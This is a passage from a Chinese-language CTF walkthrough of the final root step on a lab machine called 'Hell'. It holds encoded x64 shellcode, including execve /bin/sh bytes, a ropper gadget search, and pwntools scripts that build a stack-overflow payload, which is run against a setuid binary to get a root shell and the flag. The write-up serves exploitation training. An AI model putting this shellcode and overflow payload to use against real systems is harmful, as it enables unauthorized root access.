Attempting to encode payload with 1 iterations of x64/xor
x64/xor succeeded with size 87 (iteration=0)
x64/xor chosen with final size 87
Payload size: 87 bytes
Final size of python file: 501 bytes
shellcode =  b""
shellcode += b"\x48\x31\xc9\x48\x81\xe9\xfa\xff\xff\xff\x48"
shellcode += b"\x8d\x05\xef\xff\xff\xff\x48\xbb\xa1\x79\xdd"
shellcode += b"\x6b\xf3\xa3\xd2\xab\x48\x31\x58\x27\x48\x2d"
shellcode += b"\xf8\xff\xff\xff\xe2\xf4\xe9\xc1\xf2\x09\x9a"
shellcode += b"\xcd\xfd\xd8\xc9\x79\x44\x3b\xa7\xfc\x80\xcd"
shellcode += b"\xc9\x54\xbe\x3f\xad\xf1\x3a\xa1\xa1\x79\xdd"
shellcode += b"\x44\x91\xca\xbc\x84\xc3\x18\xae\x03\xf3\xf5"
shellcode += b"\x85\xff\xff\x13\xe6\x33\xfc\xa6\xd2\xab"
```

我们的 payload 构成 shellcode + AAAA...(垃圾数据) + call rax

```text
$ python -c 'print("A"*264+"B"*4)'

$ ropper --file strlen --jmp rax



JMP Instructions
================


0x0000000000401014: call rax;
0x000000000040112c: jmp rax;
0x000000000040116e: jmp rax;

3 gadgets found
```

\x90 是 nop

```text
from pwn import *

offset = 264
shellcode =  b""
shellcode += b"\x48\x31\xc9\x48\x81\xe9\xfa\xff\xff\xff\x48"
shellcode += b"\x8d\x05\xef\xff\xff\xff\x48\xbb\xa1\x79\xdd"
shellcode += b"\x6b\xf3\xa3\xd2\xab\x48\x31\x58\x27\x48\x2d"
shellcode += b"\xf8\xff\xff\xff\xe2\xf4\xe9\xc1\xf2\x09\x9a"
shellcode += b"\xcd\xfd\xd8\xc9\x79\x44\x3b\xa7\xfc\x80\xcd"
shellcode += b"\xc9\x54\xbe\x3f\xad\xf1\x3a\xa1\xa1\x79\xdd"
shellcode += b"\x44\x91\xca\xbc\x84\xc3\x18\xae\x03\xf3\xf5"
shellcode += b"\x85\xff\xff\x13\xe6\x33\xfc\xa6\xd2\xab"
nop = b"\x90" * (offset - len(shellcode))
call_rax = b"\x14\x10\x40"

payload = nop + shellcode + call_rax
with open("payload.bin", "wb") as f:
    f.write(payload)
```

或者:

```text
exp3.py:
from pwn import *

offset = 264
shellcode  = b""
shellcode += b"\x6a\x3b\x58\x99\x52\x48\xbb\x2f"
shellcode += b"\x2f\x62\x69\x6e\x2f\x73\x68\x53"
shellcode += b"\x54\x5f\x52\x57\x54\x5e\x0f\x05"
nop = b"\x90" * (offset - len(shellcode))
rip = b"\x60\xe7\xff\xff\xff\x7f"

payload = nop + shellcode + rip
with open("payload.bin", "wb") as f:
    f.write(payload)
```

上传 payload.bin 过去

```text
(remote) gato@hell:/opt/projects$ ./strlen $(cat payload.bin)

█▀ ▀█▀ █▀█ █   █▀▀ █▄ █
▄█  █  █▀▄ █▄▄ ██▄ █ ▀█
```

[*] String: xxx(过滤了)

```text
[+] Length: 270

# id
uid=0(root) gid=1000(gato) groups=1000(gato)
# bash
root@hell:/root# cat flag.txt

█▀█ █▀█ █▀█ ▀█▀   █ █ █▀▀ █   █
█▀▄ █▄█ █▄█  █    █▀█ ██▄ █▄▄ █▄▄

Flag 11: HELL{0V3RF10W_F0R_B3G1NN3R5}

Congratulations on completing this CTF!


- Do you want to tell me what you thought or if you would add/change anything?
- Do you want to support me by following me on the networks?
- Have you found any unexpected route?

Contact me through the following links:

Github:    https://github.com/GatoGamer1155
Twitter:   https://twitter.com/GatoGamer1155
YouTube:   https://www.youtube.com/@GatoGamer1155
Discord:   https://discord.com/users/866396648691597374
Instagram: https://www.instagram.com/GatoGamer1155
```
